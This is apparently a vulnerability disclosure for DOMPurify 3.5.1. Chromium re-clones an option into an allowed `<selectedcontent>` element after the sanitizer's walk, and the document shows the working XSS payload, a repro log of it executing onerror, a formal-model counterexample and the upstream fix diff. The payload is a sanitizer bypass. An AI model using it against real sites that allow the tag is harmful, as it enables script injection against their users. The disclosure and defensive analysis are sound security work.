# DOMPurify 3.5.1 re-clones `<selectedcontent>` after the walk when the tag is explicitly allowed

`dompurify@3.5.1`, published 2026-12-02, still returns an unsanitized browser re-clone when a configuration explicitly allows the `<selectedcontent>` element. The prior advisory CVE-2026-47423 (GHSA-87xg-pxx2-7hvx) stopped allowing the tag by default; the installed 3.5.1 includes in-place mirror handling, but the opt-in non-in-place path has no post-walk re-sanitization. In Chromium 159, a payload whose `<option>` is wrapped in `<foo>` causes the browser to re-clone the selected option into the already-visited `<selectedcontent>` while the wrapper is removed, and the returned string executes `onerror`. Upstream commit `b59067f5121e58c02d4de6f94aababfd363209e7` (`chore: applied further hardening for <selectedcontent> handling (#1786)`, 2026-12-18T14:26:49Z) adds a post-walk mirror pass and a `SECURITY.md` caveat; the latest release predates it as of 2026-12-19.

## The bug

The installed `dompurify@3.5.1` `src/purify.ts:3089-3092` walks the tree once with `_createNodeIterator(walkRoot)`. Lines 600-604 document that `selectedcontent` is in `DEFAULT_FORBID_CONTENTS` because the engine mirrors the selected `<option>` into it and re-mirrors on removal, assuming the content duplicates the separately sanitized option. The in-place path creates `_observeMirrorTargets` at lines 3084-3087 and neutralizes copies in `finally` at lines 3104-3106, but the non-in-place path performs no pass over surviving mirrors after the forward walk.

With `{ADD_TAGS: ['selectedcontent']}`, the tag and its newly cloned children survive. During the walk, removing the `<foo>` wrapper changes the selection and Chromium re-clones the selected `<option>` into the `<selectedcontent>` node that the iterator has already passed. The `<img src=x onerror=...>` in that clone is never sanitized. The first advisory, GHSA-87xg-pxx2-7hvx published 2026-06-01, affected `3.4.4` and was fixed in `3.4.5`; default configuration now strips the tag and is safe, as the negative control confirms.

A fresh `dompurify@3.5.1` install was served from non-loopback `172.31.2.11:39629` (opt-in) and `172.31.2.11:39630` (default) and loaded in Google Chrome for Testing 159.0.8154.6. The opt-in page executed the injected handler; the default page stripped `<selectedcontent>` and did not execute it.

```console
$ DOMPURIFY_NODE_MODULES=…/node_modules node audit/repro/dompurify-selectedcontent-mirror-xss.mjs
case=default version=3.5.1 target=http://172.31.2.11:39630/
case=default dirty=<select><button><selectedcontent></selectedcontent></button><foo><option selected><img src=x onerror="document.documentElement.setAttribute('data-xss','executed')"></option></foo></select>
case=default browser=Google Chrome for Testing 159.0.8154.6
case=default support=HTMLSelectedContentElement=function
case=default sanitized=<select><button></button><option selected=""><img src="x"></option></select>
case=default sink_innerHTML=<select><button></button><option selected=""><img src="x"></option></select>
case=default data_xss_executed=false
case=default html_tag=<html>
case=allowed_selectedcontent version=3.5.1 target=http://172.31.2.11:39629/
case=allowed_selectedcontent dirty=<select><button><selectedcontent></selectedcontent></button><foo><option selected><img src=x onerror="document.documentElement.setAttribute('data-xss','executed')"></option></foo></select>
case=allowed_selectedcontent browser=Google Chrome for Testing 159.0.8154.6
case=allowed_selectedcontent support=HTMLSelectedContentElement=function
case=allowed_selectedcontent sanitized=<select><button><selectedcontent><img src="x" onerror="document.documentElement.setAttribute('data-xss','executed')"></selectedcontent></button><option selected=""><img src="x"></option></select>
case=allowed_selectedcontent sink_innerHTML=<select><button><selectedcontent><img src="x"></selectedcontent></button><option selected=""><img src="x"></option></select>
case=allowed_selectedcontent data_xss_executed=true
case=allowed_selectedcontent html_tag=<html data-xss="executed">
RESULT: explicit ADD_TAGS selectedcontent mirror executes onerror; default config strips the tag and does not execute
```

An exact-version OSV query for `dompurify@3.5.1` returned `{}`; the package-wide OSV records include the older GHSA-87xg-pxx2-7hvx fixed at 3.4.5, and the existing ledger entry for 3.5.1 is the separate `SAFE_FOR_TEMPLATES` table-reorder issue. GitHub's latest release is `3.5.1`, published 2026-12-02T11:04:16Z, and no published advisory describes the opt-in mirror pass in PR #1786.

CVSS 3.1 is **4.7** (`AV:N/AC:H/PR:N/UI:R/S:C/C:L/I:L/A:N`). Preconditions: configuration explicitly allows `selectedcontent` through `ADD_TAGS`, `ALLOWED_TAGS`, or an equivalent function check; the browser implements `HTMLSelectedContentElement`; attacker-controlled HTML reaches the live DOM and a victim views the sanitized result. Upstream describes the change as further hardening and documents the opt-in caveat, and the default configuration is not affected.

## The model

A sanitizer result must not carry an armed event handler to the live DOM. The model covers the opt-in configuration, the forward walk, the later browser re-clone, and insertion into the document.

```ts
let selectedContentAllowed = false;
let mirrorBeforeOptionParsed = false;
let forwardWalkCompleted = false;
let browserReclonedAfterWalk = false;
let unsanitizedHandlerReachedDom = false;

export function allowSelectedContentInConfig(): void {
  if (selectedContentAllowed) return;
  selectedContentAllowed = true;
}

export function parseMirrorBeforeOption(): void {
  if (!selectedContentAllowed || mirrorBeforeOptionParsed) return;
  mirrorBeforeOptionParsed = true;
}

export function completeForwardSanitizerWalk(): void {
  if (!mirrorBeforeOptionParsed || forwardWalkCompleted) return;
  forwardWalkCompleted = true;
}

export function browserReclonesOptionIntoVisitedMirror(): void {
  if (!forwardWalkCompleted || browserReclonedAfterWalk) return;
  browserReclonedAfterWalk = true;
}

export function insertSanitizedStringIntoDom(): void {
  if (!browserReclonedAfterWalk || unsanitizedHandlerReachedDom) return;
  unsanitizedHandlerReachedDom = true;
}

export function sanitizedOutputHasNoArmedHandlers(): boolean {
  return !unsanitizedHandlerReachedDom;
}
```

## What TLA-ts found

```text
Error: Invariant sanitizedOutputHasNoArmedHandlers is violated.

State 1: <Initial predicate>
/\ selectedContentAllowed = FALSE
/\ mirrorBeforeOptionParsed = FALSE
/\ forwardWalkCompleted = FALSE
/\ browserReclonedAfterWalk = FALSE
/\ unsanitizedHandlerReachedDom = FALSE

State 2: <allowSelectedContentInConfig>
/\ selectedContentAllowed = TRUE
/\ mirrorBeforeOptionParsed = FALSE
/\ forwardWalkCompleted = FALSE
/\ browserReclonedAfterWalk = FALSE
/\ unsanitizedHandlerReachedDom = FALSE

State 3: <parseMirrorBeforeOption>
/\ selectedContentAllowed = TRUE
/\ mirrorBeforeOptionParsed = TRUE
/\ forwardWalkCompleted = FALSE
/\ browserReclonedAfterWalk = FALSE
/\ unsanitizedHandlerReachedDom = FALSE

State 4: <completeForwardSanitizerWalk>
/\ selectedContentAllowed = TRUE
/\ mirrorBeforeOptionParsed = TRUE
/\ forwardWalkCompleted = TRUE
/\ browserReclonedAfterWalk = FALSE
/\ unsanitizedHandlerReachedDom = FALSE

State 5: <browserReclonesOptionIntoVisitedMirror>
/\ selectedContentAllowed = TRUE
/\ mirrorBeforeOptionParsed = TRUE
/\ forwardWalkCompleted = TRUE
/\ browserReclonedAfterWalk = TRUE
/\ unsanitizedHandlerReachedDom = FALSE

State 6: <insertSanitizedStringIntoDom>
/\ selectedContentAllowed = TRUE
/\ mirrorBeforeOptionParsed = TRUE
/\ forwardWalkCompleted = TRUE
/\ browserReclonedAfterWalk = TRUE
/\ unsanitizedHandlerReachedDom = TRUE
```

## The fix

Upstream re-sanitizes surviving mirror copies after the walk when the configuration allows `<selectedcontent>`:

```diff
diff --git a/src/purify.ts b/src/purify.ts
--- a/src/purify.ts
+++ b/src/purify.ts
@@ -2524,6 +2524,37 @@ function createDOMPurify(window: WindowLike = getGlobal()): DOMPurify {
     }
   };

+  /**
+   * The engine copies the selected <option> into <selectedcontent>, and
+   * copies it again whenever the walk changes the selection, e.g. by removing
+   * a wrapper around the option. A copy made after the walk passed
+   * <selectedcontent> holds whatever the option held at that moment, so
+   * every surviving copy gets a pass of its own once the walk is done.
+   * Nothing to do unless a configuration allows the element; IN_PLACE has
+   * its own handling, see in-place.ts.
+   *
+   * @param root the walk root or a template's content
+   */
+  const _sanitizeMirrorCopies = function (root: any): void {
+    if (!ALLOWED_TAGS.selectedcontent && !extraTagCheck) {
+      return;
+    }
+
+    const mirrors = root.querySelectorAll?.('selectedcontent');
+    if (!mirrors || mirrors.length === 0) {
+      return;
+    }
+
+    arrayForEach(arraySlice(mirrors), (mirror: Element) => {
+      const iterator = _createNodeIterator(mirror);
+      /* The first node is the mirror itself, which the walk has handled */
+      let node = iterator.nextNode();
+      while ((node = iterator.nextNode())) {
+        _sanitizeNode(node, mirror);
+      }
+    });
+  };
+
   const _isSanitizedShadowRoot = function (shadowRoot: unknown): boolean {
     return (
       SANITIZED_SHADOW_ROOTS !== null &&
@@ -2564,6 +2595,8 @@ function createDOMPurify(window: WindowLike = getGlobal()): DOMPurify {
       }
     }

+    _sanitizeMirrorCopies(fragment);
+
     /* An expression can form across text nodes once a separating element is
        removed, so scrub the fragment as a whole. Own data only: nested
        template contents and shadow roots are scrubbed by their own call.
@@ -2797,6 +2830,8 @@ function createDOMPurify(window: WindowLike = getGlobal()): DOMPurify {

       if (inPlace) {
         inPlaceTree.sanitizeUnvisitedNodes(dirty as Node, inPlaceNodes);
+      } else {
+        _sanitizeMirrorCopies(body);
       }
     } catch (error) {
       if (inPlace) {
diff --git a/SECURITY.md b/SECURITY.md
--- a/SECURITY.md
+++ b/SECURITY.md
@@ -36,6 +36,12 @@ finding is a hardening bug and not a bypass of a guarantee:
   at that point.
 - **`SAFE_FOR_TEMPLATES` and anything but `{{ }}`, `${ }` and `<% %>`.** Other
   template syntaxes and framework directives are not scrubbed.
+- **`<selectedcontent>` allowed through configuration.** The engine copies the
+  selected `<option>` into it whenever the selection changes, on its own
+  schedule and also after the sanitizer has passed the element. DOMPurify
+  removes the element by default, and that is the guarantee. When a
+  configuration allows it, the copies are sanitized again after the walk, but
+  what the engine does with this element is new and still changing.
 - **`IN_PLACE` with hooks or custom elements that keep changing the tree.**
   DOMPurify fails closed where it can, see the README for the two cases it
   cannot follow.
```
